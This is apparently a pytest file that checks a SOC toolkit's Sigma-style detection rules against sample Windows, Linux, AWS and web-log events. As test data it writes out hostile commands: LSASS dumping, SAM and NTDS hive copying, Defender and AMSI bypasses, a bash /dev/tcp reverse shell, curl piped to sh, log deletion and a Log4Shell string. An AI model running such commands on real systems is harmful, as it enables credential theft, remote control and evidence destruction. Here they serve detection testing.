"""Every bundled rule must fire on the activity it describes."""

import pytest

from soc_agent_toolkit import sigma
from soc_agent_toolkit.parser import parse_events

RULES = sigma.load_rules()
SYSMON = {"Channel": "Microsoft-Windows-Sysmon/Operational", "Computer": "PC1"}
SECURITY = {"Channel": "Security", "Computer": "DC1"}


def proc(command, image="C:\\x.exe", parent="C:\\Windows\\explorer.exe"):
    return {**SYSMON, "EventID": 1, "CommandLine": command, "Image": image, "ParentImage": parent}


def aws(name, **extra):
    return {"eventName": name, "eventSource": "x.amazonaws.com", **extra}


PS = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
CASES = {
    "Shadow Copy Deletion": proc("vssadmin.exe delete shadows /all /quiet"),
    "LSASS Memory Dump by Command Line": proc("rundll32 C:\\windows\\system32\\comsvcs.dll, MiniDump 624 x full"),
    "Suspicious Access to LSASS": {
        **SYSMON, "EventID": 10, "TargetImage": "C:\\Windows\\system32\\lsass.exe",
        "SourceImage": "C:\\Users\\a\\x.exe", "GrantedAccess": "0x1410",
    },
    "Encoded PowerShell Command": proc("powershell -nop -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBi", PS),
    "PowerShell Download Cradle": proc("powershell IEX (New-Object Net.WebClient).DownloadString('http://x')", PS),
    "AMSI Bypass in PowerShell": {
        "EventID": 4104, "Channel": "Microsoft-Windows-PowerShell/Operational", "Computer": "PC1",
        "ScriptBlockText": "[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')",
    },
    "Microsoft Defender Disabled": proc("powershell Set-MpPreference -DisableRealtimeMonitoring $true", PS),
    "Windows Event Log Cleared": {**SECURITY, "EventID": 1102},
    "Office Application Starts a Shell": proc("cmd /c x", "C:\\Windows\\System32\\cmd.exe", "C:\\Office\\WINWORD.EXE"),
    "Web Server Starts a Shell": proc("cmd /c whoami", "C:\\Windows\\System32\\cmd.exe", "C:\\inetsrv\\w3wp.exe"),
    "System Binary Used to Download a File": proc("certutil.exe -urlcache -split -f http://x/a.exe"),
    "Script Execution through a System Binary": proc("mshta.exe http://x/a.hta"),
    "PsExec Service Installed": {"EventID": 7045, "Channel": "System", "Computer": "PC1", "ServiceName": "PSEXESVC"},
    "Service with Suspicious Command": {
        "EventID": 7045, "Channel": "System", "Computer": "PC1", "ServiceName": "a", "ImagePath": "%COMSPEC% /c echo x",
    },
    "Account Added to a Privileged Group": {
        **SECURITY, "EventID": 4728, "TargetUserName": "Domain Admins", "SubjectUserName": "eve",
    },
    "Kerberos Service Ticket with RC4": {
        **SECURITY, "EventID": 4769, "TicketEncryptionType": "0x17", "ServiceName": "sqlsvc",
    },
    "Directory Replication by a User Account": {
        **SECURITY, "EventID": 4662, "SubjectUserName": "eve",
        "Properties": "%%7688 {1131f6ad-9c07-11d1-f79f-00c04fc2dcd2}",
    },
    "Active Directory Database Copied": proc('ntdsutil "ac i ntds" "ifm" "create full c:\\t" q q'),
    "Registry Credential Hive Saved": proc("reg.exe save hklm\\sam c:\\t\\sam"),
    "Autostart Entry in a Suspicious Folder": {
        **SYSMON, "EventID": 13, "TargetObject": "HKU\\S-1\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Upd",
        "Details": "C:\\Users\\Public\\u.exe",
    },
    "Scheduled Task Runs a Script Interpreter": proc("schtasks /create /tn x /tr \"powershell -f a.ps1\" /sc daily"),
    "Rclone Copies Data to Cloud Storage": proc("rclone.exe copy D:\\Finance remote:x"),
    "Reverse Shell Command": "Mar  4 10:00:00 web1 sudo: www : COMMAND=/bin/bash -c bash -i >& /dev/tcp/1.2.3.4/443 0>&1",
    "Script Downloaded and Run at Once": "Mar  4 10:00:00 web1 sudo: bob : COMMAND=/bin/sh -c curl http://x/a | sh",
    "SSH Authorized Keys Modified": "Mar  4 10:00:00 w sudo: bob : COMMAND=/bin/sh -c echo k >> /root/.ssh/authorized_keys",
    "Linux Log Tampering": "Mar  4 10:00:00 web1 sudo: bob : COMMAND=/bin/rm -f /var/log/auth.log",
    "AWS CloudTrail Logging Stopped": aws("StopLogging"),
    "AWS Root Account Login": aws("ConsoleLogin", userIdentity={"type": "Root"}),
    "AWS Console Login without MFA": aws(
        "ConsoleLogin", userIdentity={"type": "IAMUser"}, additionalEventData={"MFAUsed": "No"},
        responseElements={"ConsoleLogin": "Success"},
    ),
    "Web Attack Pattern in Request": '1.2.3.4 - - "GET /?q=${jndi:ldap://x/a} HTTP/1.1" 200',
}  # fmt: skip


def titles(raw):
    alerts = parse_events(raw).alerts
    assert len(alerts) == 1
    return [rule.title for rule in RULES.evaluate(alerts[0])]


def test_every_rule_has_a_case():
    assert {rule.title for rule in RULES.rules} == set(CASES)


@pytest.mark.parametrize("title", CASES)
def test_rule_fires(title):
    assert title in titles(CASES[title])


@pytest.mark.parametrize(
    "raw",
    [
        proc("notepad.exe C:\\notes.txt", "C:\\Windows\\notepad.exe"),
        proc("powershell.exe -ExecutionPolicy RemoteSigned -File C:\\it\\inventory.ps1", PS),
        proc("vssadmin list shadows"),
        proc("schtasks /query /tn Backup"),
        {**SYSMON, "EventID": 10, "TargetImage": "C:\\Windows\\system32\\lsass.exe",
         "SourceImage": "C:\\Windows\\System32\\svchost.exe", "GrantedAccess": "0x1410"},
        {**SECURITY, "EventID": 4769, "TicketEncryptionType": "0x17", "ServiceName": "PC1$"},
        {**SECURITY, "EventID": 4728, "TargetUserName": "Printer Users"},
        {**SECURITY, "EventID": 4624, "TargetUserName": "ann"},
        aws("DescribeInstances"),
        aws("StopLogging", errorCode="AccessDenied"),
        "Mar  4 10:00:00 web1 sudo: bob : COMMAND=/usr/bin/apt update",
        "Mar  4 10:00:00 web1 sshd[1]: Accepted publickey for bob from 10.0.0.5 port 22",
    ],
)  # fmt: skip
def test_ordinary_activity_does_not_fire(raw):
    assert titles(raw) == []
